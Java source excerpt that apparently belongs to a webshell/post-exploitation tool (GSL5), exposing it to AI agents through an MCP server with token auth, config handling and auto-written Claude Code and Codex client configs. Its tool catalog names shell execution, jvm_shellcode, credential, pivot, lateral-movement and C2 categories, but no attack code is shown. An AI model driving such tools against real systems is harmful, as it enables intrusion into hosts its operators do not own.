    public static synchronized McpServerBootstrap startWithConfig(McpConfig cfg, McpService service) throws IOException {
        if (running && bootstrap != null) {
            return bootstrap;
        }
        ensureAuthToken();
        if (authToken == null || authToken.trim().isEmpty()) {
            throw new IllegalStateException("MCP server requires a non-empty Bearer token (set GSL5_MCP_TOKEN or profile/mcp.token)");
        }
        McpConfig effective = cfg != null ? cfg : McpConfig.loadDefaults(DEFAULT_PORT, DEFAULT_BIND);
        initRuntimeSubsystems(effective);
        bootstrap = new McpServerBootstrap(
                effective, securityFilter, observability, sessionManager, taskManager, shellCache, outputPager);

        McpService delegate = service != null ? service : new McpService(true);
        try {
            bootstrap.start(delegate);
        } catch (IOException ioe) {
            stopServer(true);
            throw ioe;
        } catch (RuntimeException re) {
            stopServer(true);
            throw re;
        }
        running = true;
        bindHost = effective.getBindHost();
        port = bootstrap.getBoundPort();
        return bootstrap;
    }

    /** Unified server stop entry point (recreates idle tool dispatcher so Web direct calls keep working). */
    public static synchronized void stopServer() {
        stopServer(true);
    }

    /** Stop MCP server; pass keepIdleReady=false only during process shutdown. */
    public static synchronized void stopServer(boolean keepIdleReady) {
        McpServerBootstrap oldBootstrap = bootstrap;
        bootstrap = null;
        running = false;
        if (keepIdleReady) {
            initRuntimeSubsystems(activeConfig != null ? activeConfig : McpConfig.loadDefaults(DEFAULT_PORT, DEFAULT_BIND));
        }
        if (oldBootstrap != null) {
            try { oldBootstrap.stop(); } catch (Throwable ignored) {}
        }
    }

    public static McpServerBootstrap getBootstrap() { return bootstrap; }
    public static McpConfig getActiveConfig() { return activeConfig; }
    public static McpSessionManager getSessionManager() { return sessionManager; }
    public static McpTaskManager getTaskManager() { return taskManager; }
    public static McpShellCache getShellCache() { return shellCache; }
    public static McpOutputPager getOutputPager() { return outputPager; }
    public static String getCurrentAuthToken() { ensureAuthToken(); return authToken; }
    public static void overrideAuthTokenForTest(String token) { authToken = token == null ? "" : token.trim(); }

    public static void invalidateShellCache(String shellId) {
        if (shellId == null || shellId.trim().isEmpty()) return;
        try { shellCache.invalidate(shellId.trim()); } catch (Throwable ignored) {}
    }

    public static synchronized void resetCachedStateForDbSwitch() {
        try { shellCache.clearAll(); } catch (Throwable ignored) {}
        disabledTools.clear();
        disabledToolsLoaded = false;
        webConfigLoaded = false;
        cachedAllToolsTemplate = null;
        try { toolDispatcher.invalidateSchemaCache(); } catch (Throwable ignored) {}
    }

    private static synchronized void ensureDisabledToolsLoaded() {
        if (disabledToolsLoaded) return;
        disabledToolsLoaded = true;
        try {
            String raw = core.Db.getSetingValue(KEY_DISABLED_TOOLS);
            if (raw != null && !raw.trim().isEmpty()) {
                Object parsed = McpJsonUtil.parseJson(raw);
                if (parsed instanceof java.util.List) {
                    for (Object item : (java.util.List<?>) parsed) {
                        if (item != null && !String.valueOf(item).trim().isEmpty()) {
                            disabledTools.add(String.valueOf(item).trim());
                        }
                    }
                }
            }
        } catch (Throwable ignored) {}
    }

    public static boolean isToolEnabled(String name) {
        if (name == null || name.trim().isEmpty()) return false;
        ensureDisabledToolsLoaded();
        return !disabledTools.contains(name.trim());
    }

    public static synchronized void setToolsEnabled(java.util.Map<String, Boolean> updates) {
        ensureDisabledToolsLoaded();
        if (updates != null) {
            for (java.util.Map.Entry<String, Boolean> e : updates.entrySet()) {
                if (e.getKey() == null || e.getKey().trim().isEmpty()) continue;
                String toolName = e.getKey().trim();
                boolean en = Boolean.TRUE.equals(e.getValue());
                if (en) disabledTools.remove(toolName);
                else disabledTools.add(toolName);
            }
        }
        try {
            java.util.List<String> sorted = new java.util.ArrayList<String>(disabledTools);
            java.util.Collections.sort(sorted);
            core.Db.updateSetingKV(KEY_DISABLED_TOOLS, McpJsonUtil.toJson(sorted));
        } catch (Throwable ignored) {}
        if (toolDispatcher != null) {
            toolDispatcher.invalidateSchemaCache();
        }
    }

    @SuppressWarnings("unchecked")
    private static synchronized void ensureWebConfigLoaded() {
        if (webConfigLoaded) return;
        webConfigLoaded = true;
        try {
            String raw = core.Db.getSetingValue(KEY_WEB_CONFIG);
            if (raw != null && !raw.trim().isEmpty()) {
                java.util.Map<String, Object> m = McpJsonUtil.parseJsonObject(raw);
                if (m.get("bindHost") != null) {
                    String h = normalizeBindHost(String.valueOf(m.get("bindHost")));
                    activeConfig.setBindHost(h);
                    if (!running) bindHost = h;
                }
                if (m.get("port") instanceof Number) {
                    int p = ((Number) m.get("port")).intValue();
                    if (p > 0 && p <= 65535) {
                        activeConfig.setPort(p);
                        if (!running) port = p;
                    }
                }
                if (m.get("mode") != null) {
                    activeConfig.setMode(String.valueOf(m.get("mode")));
                }
                if (m.get("localFileAccessEnabled") instanceof Boolean) {
                    activeConfig.setLocalFileAccessEnabled(((Boolean) m.get("localFileAccessEnabled")).booleanValue());
                }
                if (m.get("requireTlsProxyOnExternalBind") instanceof Boolean) {
                    activeConfig.setRequireTlsProxyOnExternalBind(((Boolean) m.get("requireTlsProxyOnExternalBind")).booleanValue());
                }
                if (m.get("autoStart") instanceof Boolean) {
                    webAutoStart = ((Boolean) m.get("autoStart")).booleanValue();
                }
            }
        } catch (Throwable ignored) {}
    }

    private static void saveWebConfigToDb() {
        try {
            java.util.Map<String, Object> m = new java.util.LinkedHashMap<String, Object>();
            m.put("bindHost", activeConfig.getBindHost());
            m.put("port", activeConfig.getPort());
            m.put("mode", activeConfig.getMode());
            m.put("localFileAccessEnabled", activeConfig.isLocalFileAccessEnabled());
            m.put("requireTlsProxyOnExternalBind", activeConfig.isRequireTlsProxyOnExternalBind());
            m.put("autoStart", webAutoStart);
            core.Db.updateSetingKV(KEY_WEB_CONFIG, McpJsonUtil.toJson(m));
        } catch (Throwable ignored) {}
    }

    private static void applyConfigPatch(java.util.Map<String, Object> opts) {
        if (opts == null) return;
        if (opts.get("bindHost") != null && !String.valueOf(opts.get("bindHost")).trim().isEmpty()) {
            String h = normalizeBindHost(String.valueOf(opts.get("bindHost")));
            activeConfig.setBindHost(h);
            if (!running) bindHost = h;
        }
        if (opts.get("port") != null) {
            try {
                int p = (opts.get("port") instanceof Number)
                        ? ((Number) opts.get("port")).intValue()
                        : Integer.parseInt(String.valueOf(opts.get("port")).trim());
                if (p < 1 || p > 65535) throw new IllegalArgumentException("端口必须在 1-65535 之间");
                activeConfig.setPort(p);
                if (!running) port = p;
            } catch (NumberFormatException nfe) {
                throw new IllegalArgumentException("端口格式无效");
            }
        }
        if (opts.get("mode") != null && !String.valueOf(opts.get("mode")).trim().isEmpty()) {
            activeConfig.setMode(String.valueOf(opts.get("mode")));
        }
        if (opts.get("localFileAccessEnabled") != null) {
            activeConfig.setLocalFileAccessEnabled(Boolean.parseBoolean(String.valueOf(opts.get("localFileAccessEnabled"))));
        }
        if (opts.get("requireTlsProxyOnExternalBind") != null) {
            activeConfig.setRequireTlsProxyOnExternalBind(Boolean.parseBoolean(String.valueOf(opts.get("requireTlsProxyOnExternalBind"))));
        }
        if (opts.get("autoStart") != null) {
            webAutoStart = Boolean.parseBoolean(String.valueOf(opts.get("autoStart")));
        }
        if (opts.get("token") != null && !String.valueOf(opts.get("token")).trim().isEmpty()) {
            setAuthToken(String.valueOf(opts.get("token")).trim(), true);
        }
    }

    private static McpConfig buildConfiguredMcpConfig() {
        McpConfig cfg = McpConfig.loadDefaults(activeConfig.getPort(), activeConfig.getBindHost());
        cfg.setMode(activeConfig.getMode());
        cfg.setLocalFileAccessEnabled(activeConfig.isLocalFileAccessEnabled());
        cfg.setRequireTlsProxyOnExternalBind(activeConfig.isRequireTlsProxyOnExternalBind());
        return cfg;
    }

    public static synchronized java.util.Map<String, Object> startFromWeb(java.util.Map<String, Object> opts) throws IOException {
        ensureWebConfigLoaded();
        ensureDisabledToolsLoaded();
        ensureAuthToken();
        boolean wasRunning = running;
        String prevHost = bindHost;
        int prevPort = port;
        applyConfigPatch(opts);
        saveWebConfigToDb();
        boolean endpointChanged = wasRunning
                && (!prevHost.equals(activeConfig.getBindHost()) || prevPort != activeConfig.getPort());
        if (endpointChanged) {
            stopServer();
            wasRunning = false;
        }
        if (!wasRunning) {
            McpConfig cfg = buildConfiguredMcpConfig();
            startWithConfig(cfg, new McpService(true));
        }
        return getStatusSnapshot(true);
    }

    public static synchronized java.util.Map<String, Object> stopFromWeb() {
        ensureWebConfigLoaded();
        stopServer();
        return getStatusSnapshot(true);
    }

    public static synchronized java.util.Map<String, Object> updateConfigFromWeb(java.util.Map<String, Object> opts) throws IOException {
        ensureWebConfigLoaded();
        boolean wasRunning = running;
        String prevHost = bindHost;
        int prevPort = port;
        applyConfigPatch(opts);
        saveWebConfigToDb();
        if (wasRunning && (!prevHost.equals(activeConfig.getBindHost()) || prevPort != activeConfig.getPort())) {
            stopServer();
            startWithConfig(buildConfiguredMcpConfig(), new McpService(true));
        }
        return getStatusSnapshot(true);
    }

    public static synchronized java.util.Map<String, Object> regenerateTokenFromWeb(String customToken) {
        ensureWebConfigLoaded();
        String next = (customToken != null && !customToken.trim().isEmpty())
                ? customToken.trim() : generateToken();
        setAuthToken(next, true);
        return getStatusSnapshot(true);
    }

    public static synchronized java.util.Map<String, Object> writeLocalClientConfigs(String client, String hostOverride, String transport) {
        ensureWebConfigLoaded();
        ensureAuthToken();
        if (!activeConfig.isLocalFileAccessEnabled()) {
            throw new IllegalStateException("当前安全策略已禁止本地文件写入 (localFileAccessEnabled=false)");
        }
        String c = (client == null || client.trim().isEmpty()) ? "all" : client.trim().toLowerCase(java.util.Locale.ROOT);
        String tr = "sse".equalsIgnoreCase(transport) ? "sse" : "http";
        String targetHost = (hostOverride != null && !hostOverride.trim().isEmpty()) ? hostOverride.trim() : preferredAccessHost();
        int curPort = running ? port : activeConfig.getPort();
        int savedPort = port;
        McpService helper = new McpService(true);
        StringBuilder report = new StringBuilder();
        port = curPort;
        try {
            if ("claude".equals(c) || "all".equals(c)) {
                report.append(helper.doWriteClaudeConfigs(false, targetHost, tr)).append("\n");
            }
            if ("codex".equals(c) || "all".equals(c)) {
                report.append(helper.doWriteCodexConfig(false, targetHost, tr)).append("\n");
            }
        } finally {
            port = savedPort;
        }
        java.util.Map<String, Object> out = new java.util.LinkedHashMap<String, Object>();
        out.put("report", report.toString().trim());
        out.put("host", targetHost);
        out.put("transport", tr);
        return out;
    }

    public static void autoStartIfEnabled() {
        ensureWebConfigLoaded();
        ensureDisabledToolsLoaded();
        if (!webAutoStart && !Boolean.parseBoolean(System.getProperty("gsl5.mcp.autostart", "false"))) {
            return;
        }
        try {
            if (!running) {
                startFromWeb(null);
                System.out.println("[GSL5-WEB] MCP auto-started on " + bindHost + ":" + port);
            }
        } catch (Throwable t) {
            Log.error(t);
            System.err.println("[GSL5-WEB] MCP auto-start failed: " + t.getMessage());
        }
    }

    public static synchronized java.util.Map<String, Object> getStatusSnapshot(boolean includeToken) {
        ensureWebConfigLoaded();
        ensureDisabledToolsLoaded();
        ensureAuthToken();
        String primary = preferredAccessHost();
        int curPort = running ? port : activeConfig.getPort();
        String curHost = running ? bindHost : activeConfig.getBindHost();

        java.util.List<java.util.Map<String, Object>> catalog = listAllToolsCatalog();
        int disabledCount = 0;
        for (java.util.Map<String, Object> t : catalog) {
            if (!Boolean.TRUE.equals(t.get("enabled"))) disabledCount++;
        }

        java.util.Map<String, Object> out = new java.util.LinkedHashMap<String, Object>();
        out.put("running", running);
        out.put("bindHost", curHost);
        out.put("port", curPort);
        out.put("mode", activeConfig.getMode());
        out.put("localFileAccessEnabled", activeConfig.isLocalFileAccessEnabled());
        out.put("requireTlsProxyOnExternalBind", activeConfig.isRequireTlsProxyOnExternalBind());
        out.put("autoStart", webAutoStart);
        out.put("canManage", includeToken);
        out.put("tokenMasked", maskToken(authToken));
        if (includeToken) {
            out.put("token", authToken);
        }
        out.put("preferredHost", primary);
        out.put("preferredMcpUrl", "http://" + primary + ":" + curPort + "/mcp");
        out.put("preferredSseUrl", "http://" + primary + ":" + curPort + "/sse");
        out.put("accessUrls", listAccessUrlsFor(curHost, curPort));
        out.put("totalTools", catalog.size());
        out.put("enabledTools", catalog.size() - disabledCount);
        out.put("disabledTools", disabledCount);

        java.util.Map<String, String> clients = new java.util.LinkedHashMap<String, String>();
        if (includeToken) {
            int savedPort = port;
            port = curPort;
            try {
                clients.put("claudeJson", buildMcpJson(primary, "http"));
                clients.put("claudeSseJson", buildMcpJson(primary, "sse"));
                clients.put("codexToml", buildCodexToml(primary, "http"));
                clients.put("claudeCli", "claude mcp add --transport http gsl5 http://" + primary + ":" + curPort
                        + "/mcp --header \"Authorization: Bearer " + authToken + "\"");
            } finally {
                port = savedPort;
            }
        }
        out.put("clientConfigs", clients);

        java.util.Map<String, Object> metrics = bootstrap != null
                ? new java.util.LinkedHashMap<String, Object>(bootstrap.collectMetrics())
                : new java.util.LinkedHashMap<String, Object>();
        int shellCount = 0;
        try { shellCount = Math.max(0, core.Db.getAllShell().size() - 1); } catch (Exception ignored) {}
        metrics.put("totalShells", shellCount);
        if (!metrics.containsKey("totalRequests")) metrics.put("totalRequests", 0L);
        if (!metrics.containsKey("totalErrors")) metrics.put("totalErrors", 0L);
        if (!metrics.containsKey("activeSessions")) metrics.put("activeSessions", 0);
        if (!metrics.containsKey("activeSseStreams")) metrics.put("activeSseStreams", 0);
        if (!metrics.containsKey("cachedShells")) metrics.put("cachedShells", shellCache != null ? shellCache.size() : 0);
        out.put("metrics", metrics);
        out.put("recentLogs", readRecentMcpAccessLogs(40));
        return out;
    }

    private static java.util.List<String> listAccessUrlsFor(String host, int p) {
        java.util.LinkedHashSet<String> urls = new java.util.LinkedHashSet<String>();
        if (host != null && !"0.0.0.0".equals(host) && !"::".equals(host) && !host.isEmpty()) {
            String h = host.startsWith("/") ? host.substring(1) : host;
            urls.add("http://" + h + ":" + p);
            if (!"127.0.0.1".equals(h)) urls.add("http://127.0.0.1:" + p);
        } else {
            for (String ip : listLocalIpv4()) urls.add("http://" + ip + ":" + p);
        }
        return new java.util.ArrayList<String>(urls);
    }

    private static java.util.List<String> readRecentMcpAccessLogs(int maxLines) {
        java.util.List<String> out = new java.util.ArrayList<String>();
        try {
            String pathStr = activeConfig != null ? activeConfig.getAccessLogPath() : null;
            if (pathStr == null || pathStr.trim().isEmpty()) return out;
            java.nio.file.Path p = java.nio.file.Paths.get(pathStr);
            if (!java.nio.file.Files.isRegularFile(p)) return out;
            java.util.List<String> lines = java.nio.file.Files.readAllLines(p, StandardCharsets.UTF_8);
            int start = Math.max(0, lines.size() - maxLines);
            for (int i = lines.size() - 1; i >= start; i--) {
                String line = lines.get(i).trim();
                if (!line.isEmpty()) out.add(line);
            }
        } catch (Throwable ignored) {}
        return out;
    }

    @SuppressWarnings("unchecked")
    private static java.util.List<java.util.Map<String, Object>> getAllToolsTemplate() {
        java.util.List<java.util.Map<String, Object>> cached = cachedAllToolsTemplate;
        if (cached != null) return cached;
        synchronized (McpService.class) {
            if (cachedAllToolsTemplate != null) return cachedAllToolsTemplate;
            String raw = new McpService(true).buildRawToolsListJson(0);
            java.util.Map<String, Object> doc = McpJsonUtil.parseJsonObject(raw);
            Object resObj = doc.get("result");
            java.util.List<java.util.Map<String, Object>> list = new java.util.ArrayList<java.util.Map<String, Object>>();
            if (resObj instanceof java.util.Map) {
                Object tObj = ((java.util.Map<?, ?>) resObj).get("tools");
                if (tObj instanceof java.util.List) {
                    for (Object item : (java.util.List<?>) tObj) {
                        if (item instanceof java.util.Map) {
                            list.add((java.util.Map<String, Object>) item);
                        }
                    }
                }
            }
            cachedAllToolsTemplate = java.util.Collections.unmodifiableList(list);
            return cachedAllToolsTemplate;
        }
    }

    @SuppressWarnings("unchecked")
    public static java.util.List<java.util.Map<String, Object>> listAllToolsCatalog() {
        ensureDisabledToolsLoaded();
        scanPluginTools();
        java.util.Map<String, java.util.Set<String>> pluginPayloads = new java.util.LinkedHashMap<String, java.util.Set<String>>();
        for (PluginToolInfo info : PLUGIN_TOOLS) {
            java.util.Set<String> pls = pluginPayloads.get(info.name);
            if (pls == null) {
                pls = new java.util.LinkedHashSet<String>();
                pluginPayloads.put(info.name, pls);
            }
            if (info.payloadName != null && !info.payloadName.isEmpty()) {
                pls.add(info.payloadName);
            }
        }

        java.util.List<java.util.Map<String, Object>> out = new java.util.ArrayList<java.util.Map<String, Object>>();
        for (java.util.Map<String, Object> rawTool : getAllToolsTemplate()) {
            String name = String.valueOf(rawTool.get("name"));
            String desc = rawTool.get("description") != null ? String.valueOf(rawTool.get("description")) : "";
            boolean isPluginTool = pluginPayloads.containsKey(name);

            java.util.List<java.util.Map<String, Object>> params = new java.util.ArrayList<java.util.Map<String, Object>>();
            java.util.Set<String> reqSet = new java.util.LinkedHashSet<String>();
            Object schemaObj = rawTool.get("inputSchema");
            if (schemaObj instanceof java.util.Map) {
                java.util.Map<String, Object> schemaMap = (java.util.Map<String, Object>) schemaObj;
                if (schemaMap.get("required") instanceof java.util.List) {
                    for (Object r : (java.util.List<?>) schemaMap.get("required")) {
                        if (r != null) reqSet.add(String.valueOf(r));
                    }
                }
                if (schemaMap.get("properties") instanceof java.util.Map) {
                    java.util.Map<String, Object> props = (java.util.Map<String, Object>) schemaMap.get("properties");
                    for (java.util.Map.Entry<String, Object> pe : props.entrySet()) {
                        java.util.Map<String, Object> pf = new java.util.LinkedHashMap<String, Object>();
                        pf.put("name", pe.getKey());
                        pf.put("required", reqSet.contains(pe.getKey()));
                        if (pe.getValue() instanceof java.util.Map) {
                            java.util.Map<?, ?> pv = (java.util.Map<?, ?>) pe.getValue();
                            pf.put("type", pv.get("type") != null ? String.valueOf(pv.get("type")) : "string");
                            pf.put("description", pv.get("description") != null ? String.valueOf(pv.get("description")) : "");
                            if (pv.get("default") != null) pf.put("defaultValue", String.valueOf(pv.get("default")));
                        } else {
                            pf.put("type", "string");
                            pf.put("description", "");
                        }
                        params.add(pf);
                    }
                }
            }

            java.util.Map<String, Object> entry = new java.util.LinkedHashMap<String, Object>();
            entry.put("name", name);
            entry.put("description", desc);
            entry.put("category", classifyToolCategory(name, isPluginTool));
            entry.put("enabled", isToolEnabled(name));
            entry.put("readOnlyAllowed", McpSecurityFilter.isReadOnlyTool(name));
            entry.put("untrustedOutput", McpSecurityFilter.isUntrustedOutputTool(name));
            entry.put("isPluginTool", isPluginTool);
            entry.put("supportedPayloads", isPluginTool
                    ? new java.util.ArrayList<String>(pluginPayloads.get(name))
                    : java.util.Collections.<String>emptyList());
            entry.put("params", params);
            entry.put("inputSchema", schemaObj);
            out.add(entry);
        }
        return out;
    }

    private static String classifyToolCategory(String name, boolean isPluginTool) {
        if (isPluginTool || name.startsWith("plugin_")) return "插件与后渗透";
        if (name.startsWith("mcp_")) return "MCP 控制与异步任务";
        if (name.startsWith("file_")) return "文件传输与管理";
        if (name.startsWith("db_")) return "远程数据库";
        if (name.startsWith("net_") || name.startsWith("pivot_") || name.startsWith("cred_")) return "内网探测与横向";
        if (name.startsWith("shell_exec") || "jvm_shellcode".equals(name) || "process_list".equals(name)) return "命令与进程控制";
        if (name.startsWith("shell_")) return "Shell 会话管理";
        return "载荷、C2 与系统配置";
    }

    public static java.util.Map<String, Object> invokeToolFromWeb(String toolName, java.util.Map<String, Object> args) {
        final McpToolDispatcher disp;
        final McpService delegate;
        synchronized (McpService.class) {
            ensureWebConfigLoaded();
            ensureDisabledToolsLoaded();
            if (!isToolEnabled(toolName)) {
                throw new IllegalStateException("MCP 工具已禁用: " + toolName);
            }
            if (toolDispatcher == null) {
                initRuntimeSubsystems(activeConfig != null ? activeConfig : McpConfig.loadDefaults(DEFAULT_PORT, DEFAULT_BIND));
            }
            disp = toolDispatcher;
            delegate = new McpService(true);
        }
        return disp.invokeDirect(toolName, args, delegate.createToolInvoker());
    }

    private void stopMcpServer() {
        if (!running && bootstrap == null) return;
        stopServer();
        refreshUiState();
        log("[MCP] \u670d\u52a1\u5df2\u505c\u6b62");
    }

    /** headless: loopback (127.0.0.1) by default for security; use TLS reverse proxy for external access. */
    public static void startHeadless(int p) {
        startHeadless(p, DEFAULT_BIND);
    }

    /**
     * headless start with bind host.
     * Token: env GSL5_MCP_TOKEN > profile/mcp.token > auto-generate.
     * Uses the exact same McpServerBootstrap pipeline as GUI mode.
     * @param p port
     * @param host 127.0.0.1 (default) / NIC IP / 0.0.0.0
     */
    public static void startHeadless(int p, String host) {
        // MCP mode: never pop UI dialogs; all errors are returned in tool responses / logged.
        GOptionPane.SUPPRESS_UI = true;
        int targetPort = p <= 0 ? DEFAULT_PORT : p;
        String targetHost = normalizeBindHost(host);
        ensureAuthToken();
        if (authToken == null || authToken.isEmpty()) {
            System.err.println("[MCP] Refusing startup without Bearer token. Set GSL5_MCP_TOKEN or create profile/mcp.token");
            System.exit(2);
            return;
        }
        System.setProperty("java.awt.headless", "true"); // \u7981\u6b62 AWT \u5f39\u7a97\uff0c\u9632\u6b62 GOptionPane \u963b\u585e MCP
        try {
            McpConfig cfg = McpConfig.loadDefaults(targetPort, targetHost);
            McpService dummy = new McpService(true);
            startWithConfig(cfg, dummy);
            String primary = preferredAccessHost();
            Log.log("[MCP] Headless bind=" + bindHost + ":" + port + " mode=" + activeConfig.getMode() + " auth=" + maskToken(authToken));

            // Compact headless output
            System.out.println();
            System.out.println("=== GSL MCP " + core.ApplicationContext.RELEASE_TAG + " ===");
            System.out.println("Bind: " + bindHost + ":" + port + " (mode=" + activeConfig.getMode() + ")");
            System.out.println("Token: " + authToken);
            if (!isLoopbackBind(bindHost)) {
                System.out.println("[WARN] Non-loopback bind active: expose externally ONLY behind a TLS reverse proxy.");
            }
            System.out.println();
            for (String u : listAccessUrls()) {
                System.out.println("  " + u + "/mcp  (Streamable HTTP - recommended)");
                System.out.println("  " + u + "/sse  (Legacy SSE)");
            }
            System.out.println();
            System.out.println("Authorization: Bearer " + authToken);
            System.out.println();
            System.out.println("Client mcp.json:");
            System.out.println(buildMcpJson(primary));
            System.out.println();
            // Auto-write Claude Code + Codex client configs
            System.out.println("[MCP] Writing client configs...");
            System.out.print(dummy.doWriteClaudeConfigs(true));
            System.out.print(dummy.doWriteCodexConfig(true));
            Runtime.getRuntime().addShutdownHook(new Thread(() -> {
                stopServer();
                System.out.println("[MCP] Server stopped.");
            }));
            try {
                Thread.currentThread().join();
            } catch (InterruptedException e) {
                stopServer();
            }
        } catch (Exception e) {
            Log.error(e);
            System.err.println("[MCP] Failed to start: " + e.getMessage());
            System.exit(1);
        }
    }

    private static String normalizeBindHost(String host) {
        return McpConfig.normalizeBindHost(host);
    }

    /** Prefer a real LAN IPv4 for external clients; fallback 127.0.0.1 */
    private static String preferredAccessHost() {
        if (bindHost != null && !bindHost.isEmpty()
                && !"0.0.0.0".equals(bindHost) && !"/0.0.0.0".equals(bindHost)
                && !"::".equals(bindHost) && !"/::".equals(bindHost)) {
            return bindHost.startsWith("/") ? bindHost.substring(1) : bindHost;
        }
        for (String ip : listLocalIpv4()) {
            if (!ip.startsWith("127.")) return ip;
        }
        return "127.0.0.1";
    }

    private static java.util.List<String> listLocalIpv4() {
        java.util.LinkedHashSet<String> ips = new java.util.LinkedHashSet<>();
        ips.add("127.0.0.1");
        try {
            java.util.Enumeration<java.net.NetworkInterface> nics = java.net.NetworkInterface.getNetworkInterfaces();
            while (nics != null && nics.hasMoreElements()) {
                java.net.NetworkInterface ni = nics.nextElement();
                try {
                    if (!ni.isUp() || ni.isLoopback() || ni.isVirtual()) continue;
                } catch (Exception ignored) { continue; }
                java.util.Enumeration<java.net.InetAddress> addrs = ni.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    java.net.InetAddress a = addrs.nextElement();
                    if (a instanceof java.net.Inet4Address && !a.isLoopbackAddress()) {
                        ips.add(a.getHostAddress());
                    }
                }
            }
        } catch (Exception ignored) {}
        return new java.util.ArrayList<>(ips);
    }

    /** All useful access base URLs for current bind/port */
    private static java.util.List<String> listAccessUrls() {
        java.util.LinkedHashSet<String> urls = new java.util.LinkedHashSet<>();
        if (bindHost != null && !"0.0.0.0".equals(bindHost) && !"::".equals(bindHost)
                && !bindHost.isEmpty()) {
            String h = bindHost.startsWith("/") ? bindHost.substring(1) : bindHost;
            urls.add("http://" + h + ":" + port);
            if (!"127.0.0.1".equals(h)) urls.add("http://127.0.0.1:" + port);
        } else {
            for (String ip : listLocalIpv4()) urls.add("http://" + ip + ":" + port);
        }
        return new java.util.ArrayList<>(urls);
    }

    private static String buildMcpJson(String host) {
        return buildMcpJson(host, "http");
    }

    private static String buildMcpJson(String host, String transport) {
        if (host == null || host.isEmpty()) host = preferredAccessHost();
        ensureAuthToken();
        boolean legacySse = "sse".equalsIgnoreCase(transport);
        StringBuilder sb = new StringBuilder();
        sb.append("{\n");
        sb.append("  \"mcpServers\": {\n");
        sb.append("    \"gsl5\": {\n");
        sb.append("      \"type\": \"").append(legacySse ? "sse" : "http").append("\",\n");
        sb.append("      \"url\": \"http://").append(host).append(":").append(port).append(legacySse ? "/sse" : "/mcp").append("\"");
        if (authToken != null && !authToken.isEmpty()) {
            sb.append(",\n");
            sb.append("      \"headers\": {\n");
            sb.append("        \"Authorization\": \"Bearer ").append(esc(authToken)).append("\"\n");
            sb.append("      }\n");
        } else {
            sb.append("\n");
        }
        sb.append("    }\n");
        sb.append("  }\n");
        sb.append("}");
        return sb.toString();
    }


    private static String getDbPath() {
        String dbPath = "data.db";
        try {
            java.lang.reflect.Field f = core.Db.class.getDeclaredField("DB_URL");
            f.setAccessible(true);
            dbPath = ((String) f.get(null)).replace("jdbc:sqlite:", "");
        } catch (Exception ignored) {}
        return dbPath;
    }


    private void log(String msg) {
        Log.log(msg);
        if (logArea != null) {
            SwingUtilities.invokeLater(() -> logArea.append(msg + "\n"));
        }
    }

    // ==================== Auth (Bearer Token) ====================

    private static String tokenFilePath() {
        File profileDir = new File("profile");
        if (!profileDir.exists()) {
            try { profileDir.mkdirs(); } catch (Exception ignored) {}
        }
        return new File(profileDir, TOKEN_FILE_NAME).getPath();
    }

    /** Load token: env GSL5_MCP_TOKEN > profile/mcp.token > auto-generate+persist. */
    private static synchronized void ensureAuthToken() {
        if (authToken != null && !authToken.trim().isEmpty()) return;
        String env = System.getenv(TOKEN_ENV);
        if (env != null && !env.trim().isEmpty()) {
            authToken = env.trim();
            return;
        }
        try {
            File f = new File(tokenFilePath());
            if (f.isFile() && f.length() > 0) {
                String t = new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8).trim();
                // first line only
                int nl = t.indexOf('\n');
                if (nl >= 0) t = t.substring(0, nl).trim();
                if (!t.isEmpty()) {
                    authToken = t;
                    return;
                }
            }
        } catch (Exception ignored) {}
        String t = generateToken();
        setAuthToken(t, true);
    }

    private static synchronized void setAuthToken(String token, boolean persist) {
        authToken = token == null ? "" : token.trim();
        if (persist && authToken != null && !authToken.isEmpty()) {
            try {
                File f = new File(tokenFilePath());
                File parent = f.getParentFile();
                if (parent != null && !parent.exists()) parent.mkdirs();
                Files.write(f.toPath(), (authToken + "\n").getBytes(StandardCharsets.UTF_8));
            } catch (Exception e) {
                Log.log("[MCP] Failed to save token: " + e.getMessage());
            }
        }
    }

    private static String generateToken() {
        byte[] buf = new byte[24];
        new java.security.SecureRandom().nextBytes(buf);
        return Base64.getUrlEncoder().withoutPadding().encodeToString(buf);
    }

    private static String maskToken(String t) {
        if (t == null || t.isEmpty()) return "(empty)";
        if (t.length() <= 8) return "****";
        return t.substring(0, 4) + "..." + t.substring(t.length() - 4);
    }

    private static boolean isLoopbackBind(String host) {
        return McpConfig.isLoopbackBind(host);
    }

    private static String queryParam(HttpExchange ex, String key) {
        try {
            String q = ex.getRequestURI() != null ? ex.getRequestURI().getRawQuery() : null;
            if (q == null) return null;
            for (String part : q.split("&")) {
                int eq = part.indexOf('=');
                if (eq > 0 && key.equalsIgnoreCase(part.substring(0, eq))) {
                    return java.net.URLDecoder.decode(part.substring(eq + 1), "UTF-8");
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    // ==================== RouteDelegate (Unified Transport via McpServerBootstrap) ====================

    @Override
    public String getAuthToken() {
        ensureAuthToken();
        return authToken;
    }

    @Override
    public void handleStreamable(HttpExchange ex, McpObservability.RequestAudit audit) throws IOException {
        String httpMethod = ex.getRequestMethod();
        if ("POST".equalsIgnoreCase(httpMethod)) {
            String protoHeader = ex.getRequestHeaders().getFirst("MCP-Protocol-Version");
            if (protoHeader != null && !protoHeader.trim().isEmpty()
                    && !SUPPORTED_PROTOCOL_VERSIONS.contains(protoHeader.trim())) {
                audit.ok = false;
                audit.errorCode = "UNSUPPORTED_PROTOCOL_VERSION";
                McpServerBootstrap.sendErrorJson(ex, audit, 400, "UNSUPPORTED_PROTOCOL_VERSION",
                        "Unsupported MCP-Protocol-Version: " + protoHeader + "; supported=" + SUPPORTED_PROTOCOL_VERSIONS);
                return;
            }
            byte[] bodyBytes = securityFilter.readBoundedBody(ex);
            audit.requestBytes = bodyBytes.length;
            String body = new String(bodyBytes, StandardCharsets.UTF_8);

            Map<String, Object> req;
            try {
                req = McpJsonUtil.parseJsonObject(body);
            } catch (Exception e) {
                audit.ok = false;
                audit.errorCode = "PARSE_ERROR";
                McpServerBootstrap.sendJson(ex, audit, 400,
                        McpEnvelope.jsonRpcError(null, -32700, "Parse error: " + e.getMessage(), null));
                return;
            }

            if (!isValidJsonRpcRequest(req)) {
                audit.ok = false;
                audit.errorCode = "INVALID_REQUEST";
                McpServerBootstrap.sendJson(ex, audit, 400,
                        McpEnvelope.jsonRpcError(req.get("id"), -32600, "Invalid Request: require jsonrpc='2.0' and string method", null));
                return;
            }

            String rpcMethod = String.valueOf(req.get("method"));
            Object rpcId = req.get("id");
            boolean isNotification = isJsonRpcNotification(req, rpcMethod);
            audit.rpcMethod = rpcMethod;
